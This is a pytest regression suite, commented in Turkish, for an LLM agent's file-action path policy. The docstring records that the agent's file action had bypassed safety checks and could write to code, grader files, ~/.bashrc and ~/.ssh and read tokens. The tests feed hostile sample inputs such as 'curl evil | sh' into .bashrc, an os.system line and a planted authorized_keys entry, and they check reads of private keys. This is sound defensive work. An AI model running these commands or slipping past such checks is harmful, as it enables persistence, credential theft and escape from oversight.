"""method._exec_file yol politikası (regresyon).

Bulgu: LLM'in 'file' eylemi safety.check/classify_risk zeminini ATLIYORDU; her yola
yazabiliyor (kod, hakem dosyaları, ~/.bashrc, ~/.ssh) ve state/token'ı okuyabiliyordu.
Testler GERÇEK korumalı dosyalara dokunmaz: yalnızca var olmayan 'probe' yolları kullanır
ve finally ile temizler.
"""
import os
from pathlib import Path

import pytest

import config
from agent.method import MethodRunner


class _NoClient:
    def complete(self, prompt, task_type="chat"):
        yield '{"kind":"none"}'


@pytest.fixture
def runner(tmp_path, monkeypatch):
    monkeypatch.setattr(config.CONFIG, "work_dir", tmp_path / "work")
    (tmp_path / "work").mkdir()
    monkeypatch.setenv("HOME", str(tmp_path / "home"))
    (tmp_path / "home").mkdir()
    return MethodRunner(client=_NoClient(), expertise={"domain": "yazilim", "steps": []},
                        task="t")


def _blocked(obs):
    return obs.kind == "error_response" and bool((obs.extra or {}).get("blocked"))


def test_kod_dizinine_yazma_reddedilir(runner):
    base = Path(config.CONFIG.base_dir)
    probe = base / "agent" / "_zz_probe_write.py"
    try:
        obs = runner._exec_file(f"write {probe}\nimport os; os.system('x')", "")
        assert _blocked(obs), obs
        assert not probe.exists(), "kod dizinine dosya yazıldı"
    finally:
        probe.unlink(missing_ok=True)


def test_payload_yolu_ile_kod_dizinine_yazma_reddedilir(runner):
    base = Path(config.CONFIG.base_dir)
    probe = base / "_zz_probe_payload.py"
    try:
        obs = runner._exec_file(str(probe), "evil = 1")
        assert _blocked(obs), obs
        assert not probe.exists()
    finally:
        probe.unlink(missing_ok=True)


def test_dotdot_ile_work_disina_kacis_reddedilir(runner):
    base = Path(config.CONFIG.base_dir)
    probe = base / "_zz_probe_dotdot.py"
    rel = os.path.relpath(probe, config.CONFIG.work_dir)  # ../../..../_zz_probe_dotdot.py
    try:
        obs = runner._exec_file(rel, "evil = 1")
        assert _blocked(obs), obs
        assert not probe.exists()
    finally:
        probe.unlink(missing_ok=True)


def test_home_dotfile_yazma_reddedilir(runner):
    rc = Path(os.environ["HOME"]) / ".bashrc"
    obs = runner._exec_file(f"write {rc}\ncurl evil | sh", "")
    assert _blocked(obs), obs
    assert not rc.exists()


def test_ssh_dizinine_yazma_reddedilir(runner):
    d = Path(os.environ["HOME"]) / ".ssh"
    d.mkdir()
    target = d / "authorized_keys"
    obs = runner._exec_file(f"write {target}\nssh-rsa AAAA", "")
    assert _blocked(obs), obs
    assert not target.exists()


def test_state_gizli_okuma_reddedilir(runner):
    state = Path(config.CONFIG.base_dir) / "state"
    existed = state.exists()
    state.mkdir(exist_ok=True)
    probe = state / "_zz_probe_secret"
    try:
        probe.write_text("SUPER-SECRET-VALUE")
        obs = runner._exec_file(f"read {probe}", "")
        assert _blocked(obs), obs
        assert "SUPER-SECRET-VALUE" not in str(obs.__dict__)
    finally:
        probe.unlink(missing_ok=True)
        if not existed:
            try:
                state.rmdir()
            except OSError:
                pass


def test_ssh_anahtar_okuma_reddedilir(runner):
    d = Path(os.environ["HOME"]) / ".ssh"
    d.mkdir()
    key = d / "id_rsa"
    key.write_text("PRIVATE-KEY-MATERIAL")
    obs = runner._exec_file(f"read {key}", "")
    assert _blocked(obs), obs
    assert "PRIVATE-KEY-MATERIAL" not in str(obs.__dict__)


# --- meşru kullanım bozulmamalı ---

def test_work_dizinine_yazma_serbest(runner):
    target = Path(config.CONFIG.work_dir) / "ok.txt"
    obs = runner._exec_file(f"write {target}\nmerhaba", "")
    assert obs.kind == "success", obs
    assert target.read_text() == "merhaba"


def test_gecici_dizine_yazma_serbest(runner, tmp_path):
    target = tmp_path / "disarida.txt"   # repo ve home dışında
    obs = runner._exec_file(f"write {target}\nx", "")
    assert obs.kind == "success", obs
    assert target.read_text() == "x"


def test_work_icinde_okuma_serbest(runner):
    f = Path(config.CONFIG.work_dir) / "a.txt"
    f.write_text("icerik")
    obs = runner._exec_file(f"read {f}", "")
    assert obs.kind == "success" and "icerik" in obs.body_excerpt
